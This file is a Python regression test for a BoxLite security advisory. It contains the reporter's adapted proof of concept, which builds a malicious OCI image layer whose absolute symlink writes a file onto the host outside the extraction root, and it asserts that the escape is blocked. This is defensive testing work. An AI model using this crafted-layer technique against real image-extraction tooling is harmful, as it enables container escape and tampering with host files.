"""Regression test for GHSA-f396-4rp4-7v2j (OCI layer symlink escape).

Adapted from the XlabAI Team / Tencent Xuanwu Lab PoC. Each run uses a
private directory for the OCI layout and the absolute symlink target.

Requirements:
  - make dev:python (build Python SDK)
  - VM runtime for integration tests (libkrun / Hypervisor.framework)
"""

from __future__ import annotations

import asyncio
import hashlib
import io
import json
import os
import tarfile
import tempfile
import time

import pytest

import boxlite

pytestmark = [pytest.mark.integration, pytest.mark.asyncio]

TARGET_RELATIVE = "boxlite_host_escape/pwned.txt"


# ── Reporter's PoC helpers ────────────────────────────────────────────────────


def sha256hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def add_entry(
    tf: tarfile.TarFile,
    name: str,
    type_: bytes,
    linkname: str = "",
    data: bytes = b"",
    mode: int = 0o644,
):
    info = tarfile.TarInfo(name=name)
    info.type = type_
    info.linkname = linkname
    info.size = len(data)
    info.mode = mode
    info.mtime = int(time.time())
    tf.addfile(info, io.BytesIO(data) if data else None)


def build_layer_tar(base_dir: str) -> bytes:
    """
    Tar entries (order matters):
      [1] SYMLINK  escape -> absolute host directory outside the extraction root
      [2] DIR      escape/boxlite_host_escape/
      [3] FILE     escape/boxlite_host_escape/pwned.txt
      [4] FILE     etc/os-release    (legitimate-looking decoy entries)
    """
    payload = (
        "===== BOXLITE SYMLINK ESCAPE: HOST FILESYSTEM WRITE =====\n"
        f"Written at: {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"Target: {os.path.join(base_dir, TARGET_RELATIVE)}\n"
        "========================================================\n"
    ).encode()

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        add_entry(tf, "escape", tarfile.SYMTYPE, linkname=base_dir, mode=0o777)
        add_entry(tf, "escape/boxlite_host_escape", tarfile.DIRTYPE, mode=0o755)
        add_entry(tf, f"escape/{TARGET_RELATIVE}", tarfile.REGTYPE, data=payload)
        add_entry(
            tf,
            "etc/os-release",
            tarfile.REGTYPE,
            data=b"ID=alpine\nVERSION_ID=3.19.0\n",
        )
    return buf.getvalue()


def build_oci_layout(out_dir: str, base_dir: str) -> None:
    blobs = os.path.join(out_dir, "blobs", "sha256")
    os.makedirs(blobs, exist_ok=True)

    def write_blob(data: bytes) -> tuple[str, int]:
        dgst = sha256hex(data)
        with open(os.path.join(blobs, dgst), "wb") as f:
            f.write(data)
        return dgst, len(data)

    layer_bytes = build_layer_tar(base_dir)
    layer_dgst, layer_sz = write_blob(layer_bytes)

    config_bytes = json.dumps(
        {
            "architecture": "amd64",
            "os": "linux",
            "config": {"Cmd": ["/bin/sh"]},
            "rootfs": {"type": "layers", "diff_ids": [f"sha256:{layer_dgst}"]},
        }
    ).encode()
    cfg_dgst, cfg_sz = write_blob(config_bytes)

    manifest_bytes = json.dumps(
        {
            "schemaVersion": 2,
            "mediaType": "application/vnd.oci.image.manifest.v1+json",
            "config": {
                "mediaType": "application/vnd.oci.image.config.v1+json",
                "digest": f"sha256:{cfg_dgst}",
                "size": cfg_sz,
            },
            "layers": [
                {
                    "mediaType": "application/vnd.oci.image.layer.v1.tar",
                    "digest": f"sha256:{layer_dgst}",
                    "size": layer_sz,
                }
            ],
        }
    ).encode()
    mf_dgst, mf_sz = write_blob(manifest_bytes)

    with open(os.path.join(out_dir, "index.json"), "w") as f:
        json.dump(
            {
                "schemaVersion": 2,
                "manifests": [
                    {
                        "mediaType": "application/vnd.oci.image.manifest.v1+json",
                        "digest": f"sha256:{mf_dgst}",
                        "size": mf_sz,
                        "annotations": {"org.opencontainers.image.ref.name": "latest"},
                    }
                ],
            },
            f,
        )

    with open(os.path.join(out_dir, "oci-layout"), "w") as f:
        json.dump({"imageLayoutVersion": "1.0.0"}, f)

    print(f"  layer    sha256:{layer_dgst[:16]}…  ({layer_sz} B)")
    print(f"  config   sha256:{cfg_dgst[:16]}…  ({cfg_sz} B)")
    print(f"  manifest sha256:{mf_dgst[:16]}…  ({mf_sz} B)")


async def main(runtime=None):
    with tempfile.TemporaryDirectory() as base_dir:
        await _run_poc(base_dir, runtime)


async def _run_poc(base_dir: str, runtime):
    layout_dir = os.path.join(base_dir, "malicious_oci_layout")
    target_file = os.path.join(base_dir, TARGET_RELATIVE)
    print("=" * 60)
    print("  PoC: BoxLite OCI Layer Extraction Symlink Escape")
    print("=" * 60)

    # [1] Build malicious OCI image
    print(f"\n[1] Building malicious OCI image → {layout_dir}")
    build_oci_layout(layout_dir, base_dir)

    # [2] Show crafted tar entries
    print("\n[2] Malicious layer tar entries:")
    with open(os.path.join(layout_dir, "index.json")) as f:  # noqa: ASYNC230 - local PoC setup, not a hot path
        idx = json.load(f)
    mf_dgst = idx["manifests"][0]["digest"].split(":")[1]
    with open(  # noqa: ASYNC230 - local PoC setup, not a hot path
        os.path.join(layout_dir, "blobs", "sha256", mf_dgst)
    ) as f:
        mf = json.load(f)
    lyr_dgst = mf["layers"][0]["digest"].split(":")[1]
    with open(  # noqa: ASYNC230 - local PoC setup, not a hot path
        os.path.join(layout_dir, "blobs", "sha256", lyr_dgst), "rb"
    ) as f:
        lyr_data = f.read()
    with tarfile.open(fileobj=io.BytesIO(lyr_data)) as tf:
        for m in tf.getmembers():
            tstr = {
                tarfile.REGTYPE: "FILE   ",
                tarfile.SYMTYPE: "SYMLINK",
                tarfile.DIRTYPE: "DIR    ",
            }.get(m.type, f"?{m.type}   ")
            suffix = f" -> {m.linkname}" if m.issym() else ""
            print(f"    {tstr}  {m.name}{suffix}")

    # [3] Confirm target absent before exploit
    print(f"\n[3] Pre-exploit — target exists? {os.path.exists(target_file)}")

    # [4] Trigger extraction (vulnerability fires before VM starts)
    print("\n[4] Loading malicious image via boxlite.SimpleBox(rootfs_path=…)")

    try:
        async with boxlite.SimpleBox(rootfs_path=layout_dir, runtime=runtime) as box:
            r = await box.exec("sh", "-c", "echo ok")
            print(f"    VM stdout: {r.stdout.strip()}")
    except Exception as e:  # noqa: BLE001 - box startup can fail in many ways; all are expected here
        # Box may fail to start (incomplete rootfs) — that's fine;
        # the symlink escape occurs during layer extraction, before VM launch.
        print(f"    Box error (expected): {type(e).__name__}: {e}")

    # [5] Verify host write
    written = os.path.exists(target_file)
    print(f"\n[5] Post-exploit — target exists? {written}")
    if written:
        print("\n  VULNERABLE — host file written successfully!")
        print(f"  Path: {target_file}")
        with open(target_file) as f:  # noqa: ASYNC230 - local PoC verification, not a hot path
            print(f.read())
    else:
        print("\n  NOT VULNERABLE (or already patched)")

    assert not written, (
        f"GHSA-f396-4rp4-7v2j: host file written via escape symlink at "
        f"{target_file} — SafeRoot containment failed"
    )


async def test_oci_symlink_escape_blocked(shared_runtime):
    """GHSA-f396-4rp4-7v2j: the PoC must not write outside the extraction root."""
    await main(runtime=shared_runtime)


if __name__ == "__main__":
    asyncio.run(main())
